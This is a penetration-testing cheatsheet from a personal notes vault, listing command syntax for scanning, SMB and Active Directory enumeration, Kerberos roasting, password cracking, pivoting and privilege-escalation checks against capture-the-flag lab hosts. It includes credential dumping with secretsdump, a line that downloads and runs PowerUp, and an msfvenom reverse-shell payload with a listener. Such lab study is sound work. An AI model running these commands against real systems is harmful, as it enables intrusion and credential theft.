---
tags: [tool, reference]
---
# Tool Cheatsheets

> Fast syntax reference. Each tool links to the note where its *use in context* is explained.
> Related: [[00-Home]] · [[Reverse Shell Cheatsheet]] · [[Wordlists]]

## Scanning → [[Nmap Deep Dive]]
```bash
nmap -p- --min-rate 10000 -T4 $IP -oN all.txt          # full TCP
nmap -p<ports> -sC -sV -O -oN deep.txt $IP             # deep
sudo nmap -sU --top-ports 100 $IP                      # UDP
nmap -p445 --script "smb-vuln-*" $IP                   # NSE vuln check
rustscan -a $IP -- -sC -sV                             # fast alt
```

## Web content → [[Web Content Discovery]] · [[Virtual Hosts and Subdomains]]
```bash
ffuf -u http://$IP/FUZZ -w <list> -e .php,.txt,.bak -ac
feroxbuster -u http://$IP -w <list> -x php,txt,bak
gobuster dir -u http://$IP -w <list> -x php,txt
ffuf -u http://$IP -H "Host: FUZZ.box.htb" -w <dns-list> -fs <size>     # vhost
whatweb http://$IP ; curl -sI http://$IP               # fingerprint
```

## SMB / AD → [[135-139-445 - SMB]] · [[AD MOC]]
```bash
smbclient -L //$IP/ -N
crackmapexec smb $IP -u '' -p '' --shares
crackmapexec smb $IP -u u -p p --users --rid-brute --pass-pol
rpcclient -U "" -N $IP -c 'enumdomusers'
enum4linux-ng -A $IP
impacket-psexec / wmiexec / smbexec DOM/u:p@$IP
impacket-secretsdump DOM/u:p@$IP
evil-winrm -i $IP -u u -p p            # or -H <hash>
bloodhound-python -u u -p p -d dom.htb -ns $IP -c all
```

## Kerberos → [[Kerberos Attacks]]
```bash
impacket-GetNPUsers dom/ -no-pass -usersfile users.txt -dc-ip $IP   # AS-REP
impacket-GetUserSPNs dom/u:p -dc-ip $IP -request                    # Kerberoast
impacket-getTGT dom/u -hashes :<hash>                               # overpass-the-hash
kerbrute userenum -d dom.htb --dc $IP users.txt
```

## LDAP / SNMP / other services
```bash
ldapsearch -x -H ldap://$IP -s base namingcontexts        # → [[389 - LDAP]]
snmpwalk -v2c -c public $IP ; snmp-check $IP              # → [[161 - SNMP]]
showmount -e $IP                                          # → [[111 - RPCbind and NFS]]
redis-cli -h $IP                                          # → [[6379 - Redis]]
impacket-mssqlclient u:p@$IP -windows-auth               # → [[1433 - MSSQL]]
```

## Passwords → [[Hash Cracking]] · [[Online Brute Force]]
```bash
hashcat -m <mode> hash.txt rockyou.txt -r best64.rule
john --wordlist=rockyou.txt hash.txt ; ssh2john id_rsa > h
hydra -L users.txt -P rockyou.txt <svc>://$IP -t 4
cewl -d 2 -m 5 -w cewl.txt http://box.htb
```

## Local enum → [[Linux Enumeration]] · [[Windows Enumeration]]
```bash
# Linux:   sudo -l ; find / -perm -4000 2>/dev/null ; getcap -r / 2>/dev/null ; ./linpeas.sh ; ./pspy64
# Windows: whoami /priv ; winPEASx64.exe ; IEX(...PowerUp.ps1);Invoke-AllChecks ; accesschk.exe
```

## Serving / transfer → [[File Transfers]]
```bash
python3 -m http.server 80
impacket-smbserver share . -smb2support
# target-side: wget/curl (Linux) ; certutil / IWR (Windows)
```

## Pivoting → [[Port Forwarding and Tunneling]] · [[Proxychains and SOCKS]]
```bash
ssh -D 9050 user@pivot                                   # SOCKS
./chisel server -p 8000 --reverse                        # Kali
./chisel client KALI:8000 R:socks                        # pivot
proxychains nmap -sT -Pn -n -p 22,80,445 <internal>
```

## Payloads → [[Reverse Shell Cheatsheet]]
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f exe -o s.exe
nc -lvnp 443     # listener
```
